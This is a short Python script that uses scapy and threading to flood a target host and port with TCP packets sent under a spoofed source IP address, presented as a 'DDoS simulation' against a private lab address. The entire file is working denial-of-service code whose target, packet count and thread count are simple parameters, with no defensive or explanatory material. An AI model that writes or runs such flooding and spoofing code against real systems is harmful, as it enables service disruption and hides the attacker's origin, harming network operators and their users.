from scapy.all import IP, TCP, send
import threading

def send_packet(target_ip, target_port, packet_count):
    for i in range(packet_count):
        packet = IP(src="192.168.1.200", dst=target_ip) / TCP(sport=12345, dport=target_port)
        send(packet, verbose=False)
        print(f"Packet {i+1} sent from thread {threading.current_thread().name}")

def simulate_ddos_attack(target_ip, target_port, packet_count=150, num_threads=10):
    print(f"Simulating DDoS attack on {target_ip}:{target_port} using {num_threads} threads with {packet_count} packets each...")
    threads = []

    for i in range(num_threads):
        thread = threading.Thread(target=send_packet, args=(target_ip, target_port, packet_count))
        threads.append(thread)
        thread.start()

    for thread in threads:
        thread.join()

    print("DDoS simulation complete.")

if __name__ == "__main__":
    target_ip = "192.168.1.100"
    target_port = 80
    simulate_ddos_attack(target_ip, target_port)
